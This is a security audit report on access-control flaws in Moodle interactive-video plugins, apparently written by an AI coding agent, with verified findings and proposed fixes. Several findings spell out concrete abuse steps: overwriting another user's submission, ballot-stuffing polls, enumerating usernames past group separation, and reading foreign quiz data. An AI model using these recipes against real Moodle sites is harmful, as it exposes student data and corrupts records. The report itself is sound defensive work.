**The proposed fix is safe.** `getitem` has exactly one caller in the tree — `getcontent()` at `plugins/contentbank/amd/src/util.js:36-53`, bound to the `.contentbankview` preview click at line 74 and reached only via `setupEditForm` (line 195). I grepped the whole repo and all `~/dev/moodle-local_iv*` / `moodle-mod_flexbook` dependants for `ivplugin_contentbank_getitem`: no other caller, and no learner path. Learner playback goes through `interactivevideo_output_fragment_getcontent` instead. So deriving the context from `$record->contextid` and adding `is_view_allowed()` breaks no student.

Severity corrected from high to medium: the defect is read-only, requires an existing teaching role, and the full-render escalation is bounded to system/category banks and to courses the actor is already enrolled in. It is still a genuine cross-context broken access control with a one-line-shaped fix.

</details>

---

### local_ivform submitform_form: submissionid is trusted, allowing another user's submission and its files to be overwritten

**Where:** `/Users/uaiblaine/dev/moodle-local_ivform/classes/submitform_form.php:1004`  
**Verdict:** PARTIALLY-CONFIRMED

process_dynamic_submission() takes $submissionid = $data['submissionid'] from the AJAX form data (line 998) and, when non-zero, uses it as the row to write: $data['id'] = $submissionid at line 1004, file_save_draft_area_files(..., $data['contextid'], $filecomponent, 'text1', $data['id']) at line 1095 (which deletes the files already in that area and replaces them), and update_record($logtable, $data) at line 1110 with $data['userid'] forced to $USER->id (line 984). The row is never read back to confirm it belongs to the submitting user, and $contextid comes from the same untrusted form data, so it need not be the context the target row lives in. The access gate is check_access_for_dynamic_submission() at line 179, which requires mod/interactivevideo:addinstance -- an editing-teacher capability that is not scoped to any particular course beyond the caller-supplied contextid.

**How it fails:** An editing teacher in course A loads the dynamic form with contextid=<a module context in course A> and submissionid=<a log id belonging to a student in course B>. The submission in course B is rewritten with the teacher's content and reattributed to them, and the student's uploaded files in that text1 area are deleted.

<details><summary>Verification</summary>

The core defect is real and traceable end to end; one of the two claimed effects does not hold.

GATE (confirmed). /Users/uaiblaine/dev/moodle-local_ivform/classes/submitform_form.php:44-47 — get_context_for_dynamic_submission() returns context::instance_by_id($this->optional_param('contextid')), so the caller picks the context. Same file:179-185 — check_access_for_dynamic_submission() calls require_capability('mod/interactivevideo:addinstance', $context) (or 'mod/flexbook:addinstance' when isflexbook is set). /Users/uaiblaine/dev/moodle-mod_interactivevideo/db/access.php:31-40 defines that capability at CONTEXT_COURSE with archetypes manager + editingteacher. So the actor is an editing teacher/manager in a course of their own choosing — not a student. Core runs the gate in the constructor (/Users/uaiblaine/dev/moodle-502/public/lib/form/classes/dynamic_form.php:63-70: validate_context() then check_access_for_dynamic_submission()) and then calls process_dynamic_submission() (public/lib/form/classes/external/dynamic_form.php:69-75). Nothing else intervenes.

MISSING OWNERSHIP CHECK (confirmed; every line number in the candidate is accurate). submitform_form.php:984 $data['userid'] = $USER->id; :987-993 $data['cmid'] = (int)$data['annotationid'] and $data['annotationid'] = (int)$data['id'], both from $this->_ajaxformdata (raw AJAX data, not get_data()); :998 $submissionid = $data['submissionid'] ?? 0; :1004 $data['id'] = $submissionid; :1110 $DB->update_record($logtable, $data) with $logtable = 'interactivevideo_log' or 'flexbook_log'. The target row is never read back and neither its userid nor its cmid is compared against the authorising context — grep shows submissionid occurs only at 68/72/85/142/155/296-297/922/998-1004/1105, with no ownership or context binding. So a teacher in course A can pass submissionid = any interactivevideo_log id site-wide and have that row rewritten: userid becomes the attacker, cmid/annotationid become whatever they send, text1 becomes their JSON, timestamps reset. Log ids are sequential, so enumeration is trivial. update_record silently drops non-columns (contextid is not a column; completionid is) — schema checked at /Users/uaiblaine/dev/moodle-mod_interactivevideo/db/install.xml:99-124 — so the write succeeds cleanly.

The cmid-means-instance-id trap does not rescue this: at :992 the value written to cmid is the client's 'annotationid' param, i.e. the instance id, which matches the column's real meaning — the attacker simply controls it. Extra breadth the candidate missed: is_flexbook_submission() (submitform_form.php:944-947) short-circuits on a truthy isflexbook flag before consulting the context, so the same actor can also target flexbook_log rows.

WHAT DOES NOT HOLD. "the student's uploaded files in that text1 area are deleted" is wrong for the cross-course case. file_save_draft_area_files at :1095-1101 receives $data['contextid'] — the attacker-supplied context (course A) — not the victim row's context. The victim's files live under the victim module's context, so they survive; only the text1 JSON referencing them is destroyed, orphaning them. Deleting the victim's actual files would require addinstance in the victim's own context, i.e. already being a teacher of that course. The read path at :81-86 likewise copies files from the caller-supplied context, so there is no cross-course disclosure either.

NET: a genuine missing-authorisation defect (unvalidated $submissionid used as the update target), reachable by any editing teacher/manager anywhere on the site against any submission row in any other course — integrity damage and authorship reattribution, no disclosure. Medium stands; the file-deletion half of the failure scenario should be dropped.

Side observation, out of scope: the gate at :179-185 demands an editing-teacher capability on a path that learners drive (amd/src/form_player.js:141 builds the DynamicForm for mode 'submit', reached from amd/src/main.js:272-289 when !isEditMode()). If accurate, students cannot submit the form at all — exactly the learner-path breakage CLAUDE.md warns about. local_ivform is not a git checkout here, so I could not diff whether that check was recently tightened.

</details>

---

### local_ivpoll submit_poll: the poll item and cmid are never tied to the validated course module, and repeat inserts are unlimited

**Where:** `/Users/uaiblaine/dev/moodle-local_ivpoll/classes/external/submit_poll.php:98`  
**Verdict:** CONFIRMED

The context and $cm are derived from the caller-supplied contextid (lines 79-85) and mod/<mod>:view is required there, but the object being acted on is then chosen independently: line 98 loads the poll item by $annotationid alone ($DB->get_record($itemtable, ['id' => ..., 'type' => 'poll'])) with no check that the item belongs to $cm->instance, and line 112 stores $record->cmid = $params['cmid'] rather than the instance id of the validated $cm. helper::validate_poll_submission() only validates the option values and, for the update path, that the existing log row belongs to the submitter; for the insert path ($id = 0) it checks nothing beyond the due date -- there is no uniqueness constraint and no lookup for an existing vote by that user on that item. get_results() then counts rows by cmid+annotationid (lines 127-131, 249-253), so injected rows are counted.

**How it fails:** A student in course A repeatedly calls local_ivpoll_submit_poll with contextid=<their own activity context>, id=0, annotationid=<a poll item in course B>, cmid=<that activity's instance id> and a chosen option. Each call inserts a fresh vote, so one student decides the outcome of a poll in a course they are not enrolled in.

<details><summary>Verification</summary>

Traced end to end; the candidate holds, with one cosmetic line-number correction.

AUTHORISATION IS DERIVED FROM THE CALLER, NOT THE OBJECT. /Users/uaiblaine/dev/moodle-local_ivpoll/classes/external/submit_poll.php:79 takes the caller-supplied contextid, :82 derives $cm from it, :88 require_login($course, false, $cm), :91 require_capability('mod/'.$modname.':view', $context). Coherent, but all four lines concern the ATTACKER'S own activity. Any student enrolled in any course containing an interactivevideo passes them.

THE OBJECT IS THEN CHOSEN INDEPENDENTLY. submit_poll.php:98 loads the poll item by $params['annotationid'] alone: $DB->get_record($itemtable, ['id' => ..., 'type' => 'poll'], '*', MUST_EXIST). Nothing ties $item to $cm->instance. The parent plugin already codified the correct link: /Users/uaiblaine/dev/moodle-mod_interactivevideo/locallib.php:248-258 documents that "The item's annotationid is the only trustworthy link back to an activity" and provides resolve_item_context()/resolve_instance_context(). local_ivpoll calls neither.

THE cmid TRAP APPLIES IN THE ASSUMED DIRECTION AND CHECKS OUT. /Users/uaiblaine/dev/moodle-mod_interactivevideo/db/install.xml:128 states it outright for the log table: REFTABLE="interactivevideo" COMMENT="Despite the name, this holds the interactivevideo instance id, not course_modules.id". The client confirms: /Users/uaiblaine/dev/moodle-local_ivpoll/amd/src/utils.js:565 (submit) and :371 (results) both send cmid: annotation.annotationid, i.e. the item row's instance id. submit_poll.php:111 stores $record->cmid = $params['cmid'] verbatim, and get_results.php:127-131 and :249-253 count rows by exactly cmid + annotationid. So an injected row with the victim instance's id lands in the counted set. (Separately, submit_poll.php:84's else branch reads the same parameter as course_modules.id — the parameter is doubly untrustworthy and must not be stored at all; the value should come from $cm->instance / $item->annotationid.)

REPEAT INSERTS ARE UNBOUNDED. /Users/uaiblaine/dev/moodle-local_ivpoll/classes/helper.php:199-213: for $logid == 0 the only gate is the due date (else if (!$open)). No lookup for an existing vote by that user on that item, and db/install.xml:125-129 declares no unique key on (userid, annotationid). helper::filter_poll_vote_records keeps every row and build_result_summary counts each one with $total = count($records), so N duplicate rows from one user = N votes. This part needs no enumeration at all: a plain student can stuff the ballot in their OWN course by replaying the WS with id=0.

THE TWO IDS ARE REACHABLE WITHOUT TEACHER RIGHTS. get_results.php has the mirror defect: :110 only escalates to grade:viewall when userid != $USER->id, so setting userid to self keeps the call open to a student; :127-131 then returns a count scoped solely by caller-supplied cmid+annotationid — a working oracle to find the victim instance id; and :143 loads the item by annotationid alone, so includeaggregates returns a summary whose KEYS are the poll's option values (build_result_summary seeds $summary[$option['value']] before the empty-record early return). Those are precisely the values helper::validate_poll_submission:186-193 demands.

NOTHING BLOCKS IT. db/services.php declares local_ivpoll_submit_poll with 'ajax' => true and type 'write', so any authenticated non-guest can call it via lib/ajax/service.php. $modname derives from $cm->modname, which only forces the attacker to pick a module of the same type as the target ($itemtable = $modname.'_items'). The default filter is 'all' (utils.js:374 falls back to 'all' when text2 is empty), so get_results takes the plain unscoped $DB->get_records path at :249-253 and the foreign row is counted; only an explicitly group-filtered poll would exclude a non-member's row.

END-TO-END SCENARIO HOLDS: student enrolled in course A calls local_ivpoll_get_results with their own contextid, the victim annotationid and includeaggregates=true to read the option values and brute-force the victim instance id via the count oracle, then calls local_ivpoll_submit_poll repeatedly with contextid=<own module context>, userid=<self>, id=0, annotationid=<course B poll item>, cmid=<course B instance id> and a valid option. Each call inserts a counted vote.

SEVERITY: medium is right. Impact is integrity of poll results plus a cross-course aggregate leak via get_results — not privilege escalation, code execution or PII exfiltration. It stays above low because the unlimited-repeat half is trivially exploitable by any student with zero enumeration.

CORRECTION TO THE CANDIDATE: $record->cmid = $params['cmid'] is submit_poll.php:111; :112 is $record->annotationid. Also, validate_poll_submission's update path additionally checks $existing->annotationid === $item->id (helper.php:207), not only ownership — which does not change the conclusion.

FIX ANCHOR: after loading $item at submit_poll.php:98, require (int)$item->annotationid === (int)$cm->instance (or route through \mod_interactivevideo\interactivevideo_util::resolve_item_context()), set $record->cmid = $cm->instance rather than $params['cmid'], apply the same item-to-cm check plus $params['cmid'] = $cm->instance in get_results.php:98-131/143, and reject an insert when a poll log row already exists for (userid, annotationid) — ideally backed by a unique index.

</details>

---

### local_ivreaction enrolledusers: group separation is enforced from client-supplied flags, and usernames are returned

**Where:** `/Users/uaiblaine/dev/moodle-local_ivreaction/classes/external/users.php:103`  
**Verdict:** CONFIRMED

enrolledusers() takes groupmode, iseditor, groupids and mygroups from the request (lines 91-95) and branches on them to build the enrolment/group join at lines 102-125. Nothing derives the real group mode from the course module or verifies iseditor against a capability, so passing groupmode=NOGROUPS (0) -- or iseditor=true with empty groupids -- selects the branch at line 107 that joins only {enrol}/{user_enrolments} and drops group filtering entirely. The capability check at line 85 is has_capability('mod/interactivevideo:view', $context) on a contextid the caller chooses, and $courseid is a separate parameter that is never checked against that context. The returned structure includes u.username (line 161, execute_returns line 182), which students normally cannot see.

**How it fails:** A student in a SEPARATEGROUPS activity calls local_ivreaction_enrolledusers with contextid=<their own activity context>, courseid=<their course>, groupmode=0, iseditor=true, name="a". The response lists every enrolled user in the course with full name, username and profile picture, defeating the group separation the activity is configured to enforce.

<details><summary>Verification</summary>

The failure scenario holds end to end. I tried to refute it on four fronts and each attempt failed.

**The code is as described.**
`/Users/uaiblaine/dev/moodle-local_ivreaction/classes/external/users.php:91-95` reads `groupmode`, `iseditor`, `groupids`, `mygroups` straight off the request struct (declared at lines 54-57, `iseditor` as a plain `PARAM_BOOL` with `VALUE_DEFAULT, false`). Lines 102-125 branch on those values alone:
- `:103` `$groupmode === NOGROUPS` → line 107 join is `{enrol}` + `{user_enrolments}` only, no group predicate.
- `:104` `SEPARATEGROUPS && $iseditor && empty($groupids)` → same unfiltered branch.
- `:117` the only branch that scopes a non-editor to their own groups is reached solely because the *client* said `groupmode === SEPARATEGROUPS && !$iseditor`.

Nothing between line 75 and line 150 calls `get_fast_modinfo`, `$cm->groupmode`, `groups_get_activity_allowed_groups()` or any capability that would distinguish an editor. The plugin demonstrably knows how to do this correctly — `classes/external/post.php:128-135` derives `$cm->groupmode` from modinfo and calls `groups_get_activity_allowed_groups($cm)` — and then serialises that server-computed value back to the browser (`post.php:263`), where `amd/src/main.js:2177` writes it into `data-groupmode` and `amd/src/tribute_init.js:91-113` echoes it back to the server. That round-trip is the whole defect: an authorisation input is laundered through the DOM.

**Reachability by a student.** `mod/interactivevideo:view` is `CONTEXT_MODULE` with `student => CAP_ALLOW` (and `guest => CAP_ALLOW`) in `mod_interactivevideo/db/access.php:77-83`, so the check at `users.php:85` is satisfied by any enrolled student passing their own activity context. The function is registered `ajax => true` (`db/services.php:31-38`), so it is callable directly from `/lib/ajax/service.php` with the session sesskey — the JS `menuShowMinLength: 3` guard (`tribute_init.js:70, 95-98`) is client-side only and irrelevant to a hand-made call.

**Attempts to refute that failed:**
1. *Does the cmid-means-instance-id trap apply?* No — there is no `cmid`/`id` parameter here. `courseid` is a genuine `course.id` fed to `require_login()`, and `contextid` is resolved with `\context::instance_by_id()`. The trap does not rescue this endpoint.
2. *Does core prevent it?* No. There is no `validate_context()` call at all, and the manual `has_capability()` is the only gate. Nothing in core inspects plugin-supplied group flags.
3. *Is the search string a limiter?* No. `name` is `PARAM_TEXT` `VALUE_REQUIRED`, and an empty string passes validation; line 132 builds `'%' . strtolower('') . '%'` = `'%%'`, which matches every non-deleted, non-suspended row. One call dumps the whole course.
4. *Is `username` actually over-disclosure?* Yes, and more so than the candidate claims. Grepping `amd/src/` and `templates/` for `username` returns nothing — the client consumes only `id`, `fullname`, `picture` (`tribute_init.js:43-58, 66`). The field at `users.php:161` / `:182` is never used and leaks login identifiers to students unconditionally, in *every* branch, not just the bypassed one.

**Where the candidate overstates.** Its claim that "`$courseid` is never checked against that context" is textually true but yields little on its own: `require_login($search['courseid'], false)` at line 80 already forces the caller to be able to enter that course, so this is not a cross-course leak. The real scope is: any participant of a course can enumerate every enrolled user of that same course — full name, profile picture and username — regardless of the activity's SEPARATEGROUPS configuration and regardless of `moodle/course:viewparticipants`. That is exactly the candidate's stated failure scenario, so the verdict stands as CONFIRMED rather than PARTIALLY-CONFIRMED; only the supporting rationale needs trimming.

**Severity stays medium.** Requires an authenticated, enrolled account; no write, no cross-course reach. But it defeats a configured separation boundary and exposes usernames, which are credential-attack material. Note one adjacent aggravator worth folding into the fix: `groupids`/`mygroups` are `PARAM_TEXT` exploded on commas and fed to `get_in_or_equal` (lines 111-124) — values are bound, so no injection, but non-numeric input compared against `g.id` will raise a `dml_exception` on PostgreSQL.

**Fix shape:** derive `$cm` from the module context (or a `cmid` parameter validated against it), take `$groupmode` from `$cm->groupmode`, replace `$iseditor` with `has_capability('moodle/site:accessallgroups', $context)`, restrict the allowed group set to `groups_get_activity_allowed_groups($cm)` intersected with any requested ids, cast the ids to `(int)`, and drop `username` from both the SELECT map at `users.php:161` and `enrolledusers_returns()` at `:182` — nothing consumes it.

</details>

---

### local_ivquiz get_report_summary: the annotation id is not tied to the module whose capability was checked

**Where:** `/Users/uaiblaine/dev/moodle-local_ivquiz/ajax.php:113`  
**Verdict:** PARTIALLY-CONFIRMED

local_ivquiz_ajax_require_modcontext() (line 173) resolves the module context from the caller-supplied contextid and mod/<mod>:viewreport is required there (line 96), but the query at lines 112-115 selects from the log table on l.annotationid = :id AND l.userid IN (...) only -- neither the annotation id nor the user ids are constrained to the course module that was authorised, and the log table name is chosen from that same context. Quiz attempt payloads (text2, written at line 64) contain the full attempt data. The same unbinding affects save_attempt_data at lines 49-67, where $cmid and $completionid are written into the new log row straight from the request without being compared to $cm->instance, so a learner can file their own attempt data against a different activity's instance and completion record.

**How it fails:** A teacher who holds mod/interactivevideo:viewreport on one activity calls the get_report_summary action with contextid=<their own activity context>, id=<an interaction id from another course> and userids=<a list of ids>. The full quiz attempt data of students in a course they do not teach is returned.

<details><summary>Verification</summary>

The authorisation defect is real and traces end to end; the description of what leaks is overstated.

CONFIRMED — the object acted on is never tied to the object authorised.

/Users/uaiblaine/dev/moodle-local_ivquiz/ajax.php:173-185 `local_ivquiz_ajax_require_modcontext()` takes the caller-supplied `contextid`, does `context::instance_by_id()`, `get_coursemodule_from_id('', $modcontext->instanceid, ...)`, and returns `[$modcontext, $cm, $modname, $modname . '_log']`. It validates only that the context is a `context_module` of `interactivevideo` or `flexbook` — nothing about the ids used afterwards. `require_capability('mod/' . $modname . ':viewreport', $modcontext)` at line 96 therefore proves the caller may read reports **for that one activity**.

The query at ajax.php:112-115 is `SELECT l.* FROM {interactivevideo_log} l WHERE l.annotationid = :id AND l.userid $inselect`. `$id` comes straight from `required_param('id', PARAM_INT)` (line 97) and `$userids` from `required_param('userids', PARAM_TEXT)` (line 93, parsed at 156-165 with no membership check). Neither is compared to `$cm->instance`, and there is no `l.cmid` predicate at all.

`interactivevideo_log.annotationid` is a foreign key to `interactivevideo_items.id` (/Users/uaiblaine/dev/moodle-mod_interactivevideo/db/install.xml:129) — one global sequence across every activity on the site. So naming an item id from another course selects that other activity's rows exactly, and the `cmid`-means-instance-id trap does not rescue the code here: the correct scoping would be `l.cmid = $cm->instance` (instance id, per the trap), and it is simply absent.

The upstream fix pattern proves the intent: /Users/uaiblaine/dev/moodle-mod_interactivevideo/ajax.php:270-292 `get_logs_by_userids` derives the context **from** the annotationid (`interactivevideo_util::resolve_item_context($annotationid)`), then downgrades `$userids` to self when `viewreport` is absent. local_ivquiz does the inverse and skips the downgrade entirely.

Privilege needed: `mod/interactivevideo:viewreport` is archetyped to `editingteacher` and `manager` only (/Users/uaiblaine/dev/moodle-mod_interactivevideo/db/access.php:50-58). So the actor is an editing teacher in any one course, crossing into a course they do not teach. `$courseid`/`require_course_login()` at ajax.php:31-36 is unrelated to `$contextid` and does not constrain anything. That is a genuine boundary, and enumeration of `id` is trivial (sequential ints).

CORRECTION — the payload is not "the full quiz attempt data". `text2` is never echoed. Line 117 passes the rows through `\local_ivquiz\report_summary::build_from_logs()` (/Users/uaiblaine/dev/moodle-local_ivquiz/classes/report_summary.php:34-131), which returns per-question aggregates only: `correct`/`incorrect` as "NN% (n)" strings, `totalattempts`, and with `detail=1` the counters `t/a/c/i` plus a selected-option histogram `s`. Since the attacker chooses `userids`, passing a single id yields that one student's per-question right/wrong pattern and chosen options — real personal performance data from a foreign course, but derived, not the raw attempt blob. Hence medium, not higher.

Also worth noting for the fix, though it does not change the verdict: `get_report_summary` has no client caller anywhere under ~/dev (only `amd/src/report-summary.js:124-127 fetchReportSummary`, which goes through `quiz.getLogs`, i.e. the hardened mod_interactivevideo endpoint). Dead in the UI, live over HTTP — deleting the action is a valid remediation.

SECOND CLAIM, weaker than stated. At ajax.php:47-67 `save_attempt_data` does write `$id` (annotationid), `$cmid` and `$completionid` from the request with no comparison to `$cm->instance`, so a learner can file a row against another activity's instance and another user's completion row. But lines 43-46 pin `$userid` to `$USER->id`, and the duplicate check at 52-56 is keyed on `userid` too, so the actor can only create or clobber rows carrying **their own** userid — no overwrite of anyone else's attempt. Consequences are limited to mis-scoped rows: the reconciler's `userid`+`cmid` update (/Users/uaiblaine/dev/moodle-mod_interactivevideo/classes/completion_reconciler.php:345-348) and the delete-by-completionid sweeps (locallib.php:1622-1683) will act on rows they should not own, and the injected `text2` surfaces in a foreign activity's report if that userid is ever queried. Completion and grade are computed from `interactivevideo_completion`, not from logs, so there is no grade-tampering path. Real defect, low on its own; fix it with the same `$cmid === (int)$cm->instance` and item-ownership checks.

</details>

---

## LOW

### report.php accepts a group id on trust; no group-mode or membership check anywhere on the report path

**Where:** `/Users/uaiblaine/dev/moodle-mod_interactivevideo/report.php:34`  
**Verdict:** CONFIRMED

`$group = optional_param('group', 0, PARAM_INT)` (line 34) is handed to the report AMD module (line 103) without ever being passed through groups_get_activity_group($cm, true) or checked against the activity's group mode. The page renders groups_print_activity_menu() (classes/report_helper.php:239), which only limits what the dropdown offers. The server side is no stricter: ajax.php:230-239 requires mod/interactivevideo:viewreport and then forwards the raw `groupid` to interactivevideo_util::get_report_data_by_group(), whose group branch (locallib.php:931-943) filters solely on `{groups_members} WHERE groupid = :groupid` intersected with gradebook-role holders in the course — no groupings, no SEPARATEGROUPS enforcement, no moodle/site:accessallgroups test. The intersection with the course's own role assignments limits this to users enrolled in the same course, so it is a group-separation bypass rather than a cross-course leak.

**How it fails:** On a site where SEPARATEGROUPS is used and teachers are denied moodle/site:accessallgroups, a teacher assigned to group 1 opens report.php?id=<cm>&group=<id of group 2> (or calls ajax.php action=get_report_data_by_group with that groupid). They receive the names, identity fields, completion percentages, XP and per-interaction completion details of every student in group 2, which the group configuration is meant to hide from them.

<details><summary>Verification</summary>

Traced end to end; the claim holds, and is in fact broader than stated.

**Client path.** `/Users/uaiblaine/dev/moodle-mod_interactivevideo/report.php:34` reads `$group = optional_param('group', 0, PARAM_INT)` and hands it straight to the AMD module at `report.php:102-103` (second `init` argument). `amd/src/report.js:96-107` posts it back as `groupid` to `ajax.php`. The only group-aware core call on the page is `groups_print_activity_menu($cm, $PAGE->url, true)` at `classes/report_helper.php:239`. That function does internally call `groups_get_activity_group($cm, true, $allowedgroups)` (core `lib/grouplib.php:1131`, which honours `moodle/site:accessallgroups` at :1145 and validates the requested id against `$allowedgroups`), but report.php never reads its return value — it uses its own raw `optional_param` from line 34. Core's validation result is computed and discarded.

**Server path — the decisive one.** `ajax.php:230-239`: `resolve_instance_context($cmid)` + `require_login` + `require_capability('mod/interactivevideo:viewreport', $modulecontext)`, then `$groupid = required_param('groupid', PARAM_INT)` is forwarded unvalidated to `interactivevideo_util::get_report_data_by_group()`. So the browser page is not even needed — a direct POST reaches the same code.

**Sink.** `locallib.php:929-944`: the group branch filters on `u.id IN (SELECT userid FROM {groups_members} WHERE groupid = :groupid)` intersected with `{role_assignments}` for `gradebookroles` at the course context. No `groups_get_activity_groupmode()`, no `accessallgroups` test, no grouping restriction, and no check that the group even belongs to `$cm->course`. A repo-wide grep for `groups_get_activity_group|groups_get_all_groups|groups_get_activity_groupmode|site:accessallgroups` returns zero hits — the plugin has no group-separation logic at all.

**Worse than reported:** the `$group == 0` branch (`locallib.php:915-928`) returns every gradebook-role holder in the course with no group predicate whatsoever, so a group-restricted teacher does not even need to guess another group's id — omitting `groupid` yields the whole course. The group filter is decorative, not a control.

**Traps checked.** The cmid-means-instance-id trap is respected on this path and does not save it: `resolve_instance_context($cmid)` takes the instance id, and `get_report_data_by_group($interactivevideo, ...)` binds it as `ac.cmid = :cmid` against `interactivevideo_completion.cmid`, which is the instance id — correct on both ends. This is not a mislabelled-id bug; it is a missing group check. Not previously covered by the closed items (context derivation and the completion/log IDORs were fixed here; group separation was never in scope). Core does not enforce group separation for a module — each module must, so "core already prevents it" does not apply. Same pattern exists in the dependant `~/dev/moodle-mod_flexbook` (`classes/util.php:1050`, `report.php:33`, `classes/external/actions.php:590`).

**Why low rather than medium.** The actor must already hold `mod/interactivevideo:viewreport`, which `db/access.php:50-58` grants only to `manager` and `editingteacher` — a staff account. The site must additionally have revoked `moodle/site:accessallgroups` from that role, which is a deliberate non-default "group tutor" configuration. The intersection with the course's own role assignments keeps the leak inside the course, so no cross-course data escapes (the only cross-course residue is a weak membership oracle: which of this course's students also belong to some foreign group id). Exposed data is real — names, configured identity fields, completion percentage, XP and per-interaction completion detail for students the configuration meant to hide — but the privilege bar and the non-default precondition put this at the "minor separate-groups bypass" tier rather than medium.

**Fix.** Derive the group server-side: use `groups_get_activity_group($cm, true)` in `report.php` instead of the raw param, and in `ajax.php:234` reject a `groupid` that is not in the caller's allowed set (`groups_get_activity_groupmode($cm)`, `has_capability('moodle/site:accessallgroups', $modulecontext)`, membership check), plus force a group filter when the mode is SEPARATEGROUPS and the caller lacks accessallgroups — otherwise `groupid=0` remains an open door.

</details>

---

### view.php honours preview=1 for control flow before checking the edit capability, letting any learner suppress the view event and view-completion

**Where:** `/Users/uaiblaine/dev/moodle-mod_interactivevideo/view.php:165`  
**Verdict:** CONFIRMED

`$preview = optional_param('preview', 0, PARAM_INT)` (line 37) is capability-gated in two places — the body class at line 108 and the JS preview flag at line 530 both require mod/interactivevideo:edit — but three other uses take it on trust: line 165 `if (!$preview)` skips both the \mod_interactivevideo\event\course_module_viewed event and `$cmcompletion->set_module_viewed($cm)`; line 180 clears $getcompletion; line 516 passes literal `1` instead of $USER->id as the user id into the viewannotation AMD module. Progress writes are safe because ajax.php's save_progress re-derives access (ajax.php:198-199 with interactivevideo_util::require_user_access), so the effect is confined to logging and completion-on-view.

**How it fails:** A student appends &preview=1 to the activity URL. The activity is watched normally, but no course_module_viewed event is logged (so the teacher's activity report and the standard log show no visit) and COMPLETION_VIEW_REQUIRED is never satisfied, while an editing teacher gets the intended preview semantics only because they hold the capability.

<details><summary>Verification</summary>

The failure scenario holds end to end.

`/Users/uaiblaine/dev/moodle-mod_interactivevideo/view.php:37` reads `$preview = optional_param('preview', 0, PARAM_INT)` with no gate, and it is never reassigned or capability-filtered before use (lines 38-164 only resolve $cm/$course, require_login, check `mod/interactivevideo:view`, and build display options). At view.php:165 `if (!$preview)` an unauthenticated-for-editing value decides control flow: the `\mod_interactivevideo\event\course_module_viewed` event (view.php:166-172) and `$cmcompletion->set_module_viewed($cm)` (view.php:177) are both skipped, and the else branch at view.php:179-181 clears `$getcompletion`. Two sibling uses of the same variable ARE gated — view.php:108 (`$preview && has_capability('mod/interactivevideo:edit', $modulecontext)`) and view.php:530 — so the omission is an inconsistency, not a deliberate design.

The same class was already recognised and fixed server-side: ajax.php:186-189 re-derives `$previewmode = $previewmode && has_capability('mod/interactivevideo:edit', $modulecontext)` with the comment "Preview is an authoring feature (see view.php); a learner asserting it would otherwise opt out of having their progress recorded." The originating flag in view.php was left ungated.

I verified the `1` at view.php:516 cannot escalate. It reaches `viewannotation.js` as `userid` and is sent as the target user on every write path — `get_progress` uid (amd/src/viewannotation.js:368), `save_progress` uid (amd/src/type/base.js:1150), `save_log` userid (amd/src/type/base.js:1629), `update_timeended` userid (amd/src/viewannotation.js:1138). All are re-derived server-side by `interactivevideo_util::require_user_access()` (locallib.php:286-292), which returns early only when `$userid === $USER->id` and otherwise requires viewreport/editreport. A student sending uid=1 is rejected, so the session-only branch at locallib.php:399 (`$userid == 1 || $preview || isguestuser()`) is unreachable for them. No cross-user read or write, no privilege gain. The cmid-means-instance-id trap does not bear on this finding: view.php resolves `$cm` from `get_coursemodule_from_id`/`get_coursemodule_from_instance` correctly at lines 39/45.

One scope correction to the candidate: because every progress and log write is rejected (not merely "confined to logging and completion-on-view"), a student on `&preview=1` answers graded interactions leaving no server-side trace at all — no completion row, no interactivevideo_log row, no view event. That is an unrecorded rehearsal of interactions normally binding on first attempt, plus suppression of the teacher-visible log and of COMPLETION_VIEW_REQUIRED. No marks are gained and no other user is affected, so low severity is correct.

Precondition is realistic: any enrolled user holding `mod/interactivevideo:view` appends `&preview=1` to view.php; no sesskey, no role change, nothing core prevents. The only in-tree producers of the parameter are the editor previews at amd/src/editannotation.js:2162 and amd/src/manage.js:622, confirming it is authoring-only by intent.

Fix: gate at the source, e.g. `$preview = $preview &amp;&amp; has_capability('mod/interactivevideo:edit', $modulecontext);` immediately after the capability check at view.php:69, which then makes lines 108, 165, 516 and 530 consistent and lets the redundant per-site checks be simplified.

</details>

---

### interactions.php dereferences the video file without checking it exists

**Where:** `/Users/uaiblaine/dev/moodle-mod_interactivevideo/interactions.php:111`  
**Verdict:** PARTIALLY-CONFIRMED

For file-sourced activities, lines 103-119 do `$file = reset($files)` and then immediately call `$file->get_contextid()`. view.php:298-318 guards the identical code with `if (!$file)` and renders a notification instead. When the video file is absent — a restore without user files, a deleted file, a bulk-created activity whose upload never completed — the authoring page dies with a fatal on a method call on false rather than degrading, and the same missing-file state is reachable by an author on a page they are entitled to open.

**How it fails:** A teacher opens interactions.php for an interactivevideo whose source is 'file' but whose video file is missing (common after a course restore without user data). PHP fatals on reset($files) === false, and the interaction editor is unreachable for that activity with no actionable message.

<details><summary>Verification</summary>

The code defect is real and I could reproduce it by reading; the stated *cause* in the failure scenario is wrong, hence partial.

Confirmed part — the missing guard is unambiguous. `/Users/uaiblaine/dev/moodle-mod_interactivevideo/interactions.php:103-119`: for `source != 'url'` it does `$files = $fs->get_area_files($modulecontext->id, 'mod_interactivevideo', 'video', 0, 'filesize DESC');`, then `$file = reset($files);` (line 111) and immediately `$file->get_contextid()` (line 113) with no null check. `reset()` on an empty array returns `false`, so this is a fatal `Call to a member function get_contextid() on bool`. It fires after `echo $OUTPUT->header()` (line 98), so in production (debugging off) the teacher gets a half-rendered page with no actionable message.

The two sibling call sites of the identical block *do* guard, which is the strongest evidence the empty-area state is a state the authors have actually seen: `view.php:298-318` (`$file = reset($files); if (!$file) { $url = ''; } else { … }`, then `if (empty($url)) { echo $OUTPUT->notification(get_string('novideourl', …), 'warning'); echo $OUTPUT->footer(); die; }`) and `mod_form.php:85-96` (`$file = reset($files); if ($file) { … } else { $url = ''; }`). interactions.php is the one of three that was never given the guard.

Privilege: `mod/interactivevideo:edit` on the module, enforced at `interactions.php:56-63`. So the actor is an editing teacher on a page they are entitled to open — this is a robustness/availability defect, not a privilege-boundary one. Nothing is disclosed (production shows the standard Moodle error page) and no state is corrupted, so `low` is the right ceiling; `info` would also be defensible.

